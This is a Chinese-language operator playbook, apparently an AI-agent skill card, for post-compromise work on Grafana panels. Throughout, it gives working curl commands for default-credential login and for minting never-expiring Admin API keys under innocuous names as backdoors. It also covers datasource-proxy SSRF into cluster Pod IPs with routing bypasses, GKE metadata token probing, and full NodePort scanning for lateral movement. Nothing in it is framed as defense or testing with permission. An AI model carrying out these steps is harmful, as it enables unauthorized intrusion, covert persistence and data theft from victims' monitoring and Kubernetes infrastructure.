---
name: grafana-admin-foothold
aliases: ["进了Grafana后台干啥", "grafana登进去怎么驻留", "前手情报是干什么的"]
description: Use when 已进 Grafana 面板：持久化、数据源 SSRF、前手情报。
tags: [grafana, ssrf, 持久化, api-key, 数据源, metadata, gke, 监控面]
---

# Grafana 接管之后：持久化 → SSRF 取证 → 前手情报

> 零鉴权读面、Prom 拓扑、exporter 端口表在 `monitoring-plane-unauth-recon`，本卡不重复推。
> 本卡只管**已经登进去之后**：口令面被整体拦死怎么活下来、怎么用数据源 proxy 打内网并把
> 「头真的发出去了」证死、怎么从面板里读出上一位攻击者的痕迹。

## 0. 入口（三十秒）

- 默认口令：`admin:admin` 是产品默认；**Helm chart 默认是 `admin:prom-operator`**（chart values 里写死的，很多实例没改）。
- 版本：`GET /api/health`（无鉴权常可读）→ `{"version":"8.3.4","database":"ok"}`。
- 真伪：`GET /metrics` 出现 `grafana_build_info` 才是真 Grafana，否则是诱饵页。
- **别在路径穿越上耗轮次**：CVE-2021-43798（`/public/plugins/<plugin>/../../etc/passwd`）只影响 < 8.3.1，
  8.3.4 起已修，实测五种编码变体全部落空。版本是攻击面索引，不是攻击面本身。

## 1. 先判「口令面是不是死的」（单变量三步）

症状：`/api/login` 对**正确口令、错误口令、以及根本不存在的用户名**一律回**同一条** 401（实测 `{"message":"Scoped"}`）。

1. 用一个**不存在的用户名**发一次 `/api/login`；
2. 与正确口令的响应**逐字节对比**（状态码 + body）；
3. 完全一致 ⇒ 登录端点被整体托管/拦截（SSO 前置、反代鉴权、部署方塞了 auth proxy），
   **立刻停掉口令试错**，转第 2 节。

停手的理由不是「试不出来」，是**这个入口对所有输入返回同一个值，信息量为零**——继续打只是烧请求。

## 2. 持久化：铸造不过期 API key（不是改口令）

前提：手上还有一枚**活着的 session cookie**（`admin:admin` 初始登进来的那枚就够）。

```bash
curl -s -X POST http://T:3000/api/auth/keys \
  -H 'Content-Type: application/json' -b "grafana_session=<cookie>" \
  -d '{"name":"svc-metrics-agent","role":"Admin","secondsToLive":0}'
# -> {"id":N,"key":"eyJrIjoi..."}   96 字符，secondsToLive=0 = 永不过期
```

- **org Admin ≠ server admin**。权威判据是 `GET /api/user` 里的 **`isGrafanaAdmin`**（`true` = server admin）。
  **别拿 `GET /api/admin/users` 返 `{"message":"Not found"}` 当判据**——实测 8.5.3 上一个 `isGrafanaAdmin: true`
  的账号打该端点同样回 `{"message":"Not found"}`。按它判会把自己误降成 org 级、白丢 server admin 的动作。
  org 级能：读/建/删数据源、改 org 用户权限、建告警通道；开不了：server admin（全局用户、LDAP、插件管理）。
- **落盘 600**，之后所有动作走 `-H "Authorization: Bearer <key>"`，不再依赖 cookie。
- Grafana 9+ 备选：`POST /api/serviceaccounts` + `POST /api/serviceaccounts/<id>/tokens`（同属长效，但需 server admin）。

## 3. 数据源 proxy SSRF + 自定义 header

Grafana 的 proxy 数据源能带任意请求头，字段是 `jsonData.httpHeaderName1` + **`secureJsonData.httpHeaderValue1`**
（值必须放 secureJsonData，放 jsonData 里会被当占位符吃掉）：

```bash
curl -s -X POST http://T:3000/api/datasources -b "grafana_session=<cookie>" \
  -H 'Content-Type: application/json' -d '{
 "name":"tgs_probe","type":"prometheus","access":"proxy","url":"http://<callback-host>",
 "jsonData":{"httpHeaderName1":"Metadata-Flavor"},
 "secureJsonData":{"httpHeaderValue1":"Google"}}'
```

- 已有数据源改头：`PUT /api/datasources/<id>`，body 带完整 `jsonData` + `secureJsonData`。
- 触发：`GET /api/datasources/proxy/<id>/<任意路径>`。
- **类型会校验响应体**：拿 `type=prometheus` 打一个非 Prom 目标，返回的是 `502` 而不是上游原文。
  想直读原文的路径用 `type=loki` 或带 `access=proxy` 的通用类型，否则 502 是 Grafana 的锅，不是目标。

### 3b. 数据源 proxy 是**集群内** SSRF：直打 Pod IP（比 metadata 值钱得多）

Grafana 自己跑在集群里，`access=proxy` 的数据源请求是**从 Pod 网络内发出**的，
所以 `http://10.4.x.x:<port>`、`*.svc.cluster.local` 全部可达。GKE 有 concealment 时 metadata 本来就是死的
（§4），**这条才是登上 Grafana 之后真正该走的路**。

路径：把某个 `access=proxy` 数据源 `url` 改成 `http://<pod_ip>:<port>`（`PUT /api/datasources/<id>`，
body 带完整 `jsonData`/`secureJsonData`）→ `GET /api/datasources/proxy/<id>/<上游路径>` 直读上游原文。

**`/api/` 前缀的坑**：上游 API 自己以 `/api/` 开头时（Kafka UI、Spring 应用），Grafana 自有路由会先吃掉
`/api/...` 回 Go 风格 `404 page not found`（无 HTML）。三种绕法按序试：

1. 双斜杠：`/api/datasources/proxy/<id>//api/clusters`
2. 编码首字符：`/api/datasources/proxy/<id>/%61pi/clusters`
3. `yesoreyeram-infinity-datasource`（`jsonData.allowedHosts:["*"]`，`url` 设为上游基址）走 `POST /api/ds/query` 传相对路径。
   注意 **infinity 把 datasource url 拼在 query url 前面**：传绝对 URL 会拼成 `http://<base>http//host/path` 报 `no such host`。

判据：`{"code":5000,"message":"404 NOT_FOUND","stackTrace":"org.springframework..."}` = 打到上游了、路径不对；
`404 page not found`（无 HTML、Go 风格）= 被 Grafana 自己吃了，换绕法。

**打到上游之后的两个常见终点（先认清，别硬磕）：**

- **Kafka UI**：`/api/clusters`、`/api/clusters/<name>/topics` 能读（topic 名 / 分区数 / 副本数 / 体积），
  但 `/messages` **一定挂起**——实测 GET 等 55s 回 `000`、POST 同样 `000`。**只能拿元数据，
  不要为了读消息体重试超过两次。**
- **`enabledFeatures: []`** = 动态配置关闭 ⇒ 不能在线加 cluster / connector，
  CVE-2024-32030（Kafka Connect 反序列化）这类**整条不成立**，不用再找 Connect 端口。
- 顺带：该 UI 的 actuator 只留 `/actuator`、`/info`、`/prometheus`，`/env`、`/mappings`、`/heapdump` 全 404。
  不带 `/api/` 前缀才不被 Grafana 路由截走（上面那个坑的反向用法）。

**打之前先把靶单拉齐**：同一台节点上常还有零鉴权的 Prometheus（`/api/v1/status/config` 无认证），
`kube-state-metrics` 的 `kube_pod_info` / `kube_pod_container_info` 一条查询就出全量 Pod IP、镜像、
namespace、节点池——直接当 Pod IP 靶单用（实测 1395 容器 / 381 Pod IP / 8 节点池）。
配套动作：对节点 `-p-` 整扫，k8s 的暴露面全在 NodePort 30000-32767 段，实测一台节点一次出 21 个 NodePort，
**挑端口扫等于没扫**。

**别再指望读文件转 root**：8.5.3 实测 `/public/plugins/<p>/../../../../etc/passwd` 回 `Plugin file not found`；
`/api/admin/settings` 里 `[security] secret_key`、`[database] password` 全是 `*********`，
Grafana 自身走 SQLite 也拿不到 `grafana.db`。这条整个跳过。

完整实战链（Grafana super admin → Pod IP → Kafka UI → 生产 topic 清单）见
`references/in-cluster-pod-ip-pivot.md`。

## 4. 归因闸：目标拒绝 vs 头没带（必须做的一步）

把 `url` 指向 **webhook 捕获服务**，**从捕获端读回头列表**，必须能看到：

```
metadata-flavor: ['Google']
user-agent: ['Grafana/8.3.4']
```

看到了 ⇒ 头确实发出、UA 确实是 Grafana。**此后**打内网目标返回的 403 才能归因成「目标拒绝」。

**GKE metadata concealment 判据**：`169.254.169.254` 对
`computeMetadata/v1/instance/service-accounts/default/token`、`project/project-id`、
`instance/zone`、`instance/service-accounts/` **一律返回 Google 风格 403 HTML**，
且**加不加 `Metadata-Flavor: Google` 完全一样** ⇒ concealment 生效，Pod 拿不到实例 SA。
「头已证发出 + 全路径 403 HTML」= 定案收手，不要再换第 N 种路径写法。

## 5. 前手情报：接管后第一件事

`GET /api/datasources` 和 `GET /api/alert-notifications` 常留上一位攻击者的痕迹。实测一台 8.3.4 上：

- 告警通道 `pwn-alert` → 某 VPS webhook（`2026-06-18` 创建）——顺手 `ipinfo` + nmap 判它是不是活跳板；
- 数据源 `pwn` → 攻击者自建 MySQL（`192.142.28.77:3306`）；
- 空壳三条：`k8sapi`、`k10250`、`gcp-meta`。

**空壳数据源是免费结论**：前人已经在试 k8s API、kubelet、metadata。名字对得上就说明**他那条也没打通**，
可以把「此路不通」当已知条件，省一整轮。反向也一样：`/api/ds/query` 打 MySQL 没回显 ≠ 数据源坏，
可能只是前人配的库连不上。

## 6. 交付纪律：不可用的口令不是凭据

- `PUT /api/user/password` 返 200 `{"message":"User x changed"}`，但登录端点整体烂着 ⇒ 这口令**永远用不上**。
- 交付件里「持久凭据」一格写 **API key**，「口令」一格标**不可用**。把改出来的口令写成战果是交付缺陷
  （本卡就是这么诞生的：附录发出去后回头更正过一次）。
- 同理：`POST /api/users` 建出来的 admin 账号，登录端点死着也一样用不上——建号成功不等于可用。

## 坑

- **别把 `/api/login` 的 401 当口令错**：先做第 1 节三步对照，否则会把一整轮字典烧在死入口上。
- **别用过期 cookie 建数据源**：`401` 是 cookie 的锅不是权限的锅，重取 cookie 再发。
- **别把前人留下的 404 当自己打穿的证据**：集群内 Prometheus 被前人清成 Google 404，别写进战报。
- **别信 `/api/status` 一个端点**：非 Grafana 产品会整形成 Grafana/Portainer 的 status JSON（诱饵常见）。
  判据是**第二个端点**：真 Grafana 的 `/api/datasources` 至少回 401 JSON；只回小写纯文本 `not found` 的是别的栈。

## 参考

- `references/root-adjacent-port-census.md` — 手上已有一批宿主、要找 root 时先扫的端口表与判别；
  含 Redis `CONFIG SET dir` 直取 root、Docker 原生 API、MinIO、Portainer 初始化状态机与诱饵判别。
